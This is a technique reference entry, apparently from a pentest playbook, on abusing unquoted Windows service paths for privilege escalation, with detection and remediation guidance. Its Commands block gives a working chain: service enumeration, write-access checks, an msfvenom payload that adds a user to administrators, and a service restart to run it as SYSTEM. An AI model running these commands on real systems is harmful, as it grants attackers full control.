---
id: PE-UNQUOTED-SERVICE-PATH-2
title: "Windows Unquoted Service Path Abuse"
category: privilege-escalation
attack: ["T1574.009"]
platforms: ["windows"]
tags: ["unquoted-path", "windows-services", "path-interception", "writable-path", "localsystem"]
tools: ["sc", "powerup", "accesschk", "msfvenom"]
risk: medium
---
# Windows Unquoted Service Path Abuse

> **ATT&CK:** T1574.009 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** medium

## Overview

When a Windows service's ImagePath contains spaces and is not wrapped in quotes (e.g. C:\Program Files\My App\svc.exe), the Service Control Manager tries each space-delimited prefix with .exe appended (C:\Program.exe, then C:\Program Files\My.exe, ...). If an attacker can write an executable to one of those intermediate locations, it runs in the service's context - often SYSTEM - at service start. It is a classic, frequently automated Windows local privesc, though it requires a writable intermediate directory.

## Commands

```bash
# Current-Windows enumeration of auto-start services whose ImagePath has spaces and is not quoted - the unquoted-path candidates.
powershell -c "Get-CimInstance Win32_Service | ? {$_.PathName -match ' ' -and $_.PathName -notmatch '^\"' -and $_.StartMode -eq 'Auto'} | Select Name,PathName,StartName"
# Classic enumeration (wmic is removed by default on Windows 11 24H2+/Server 2025); review PathName values that contain spaces, are unquoted, and sit outside C:\Windows.
wmic service get name,displayname,pathname,startmode
# Confirm the current user can write to the intermediate directory where the hijack .exe must be dropped (e.g. C:\ or C:\Program Files\).
accesschk.exe -accepteula -uwdq "<INTERMEDIATE_DIR>"
# PowerUp finds unquoted-path services automatically (or run Invoke-AllChecks for the full set of checks).
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Get-UnquotedService"
# Build a payload named for the intercepted prefix: for 'C:\Program Files\My App\svc.exe' the SCM tries 'C:\Program.exe', so <PREFIX>=Program and <INTERMEDIATE_DIR>=C:\.
msfvenom -p windows/x64/exec CMD="net localgroup administrators <USER> /add" -f exe -o <PREFIX>.exe
# Drop the payload at the writable intermediate path and restart the service (or wait for reboot); it executes in the service's context, usually SYSTEM.
copy <PREFIX>.exe "<INTERMEDIATE_DIR>\<PREFIX>.exe" & sc stop <SERVICE> & sc start <SERVICE>
```

## Detection & OPSEC

Dropping an executable at an intermediate path (e.g. C:\Program.exe) is an unusual on-disk artifact caught by file-integrity monitoring and Sysmon Event ID 11 (FileCreate) in a non-standard location. At service start the SCM launches that unexpected binary, producing Sysmon Event ID 1 with an anomalous image path and services.exe parentage, plus System event log entries for the service (7034 unexpected termination, 7036 state change). EDR flags SYSTEM processes executing from writable or atypical paths. Medium-to-loud; the planted binary and the odd service launch path are strong detections.

## Remediation

Quote every service ImagePath that contains spaces (administrators fix this with 'sc config' or by editing the registry ImagePath value). Ensure standard users cannot write to the root of the system drive or to any directory along a service's path (tighten ACLs on C:\ and Program Files). Audit for unquoted paths with PowerUp/accesschk or a configuration-management baseline, and monitor Sysmon EID 1/11 for binaries launched from or created at unexpected intermediate paths.

## References

- https://attack.mitre.org/techniques/T1574/009/
- https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- https://learn.microsoft.com/en-us/windows/win32/services/service-programs

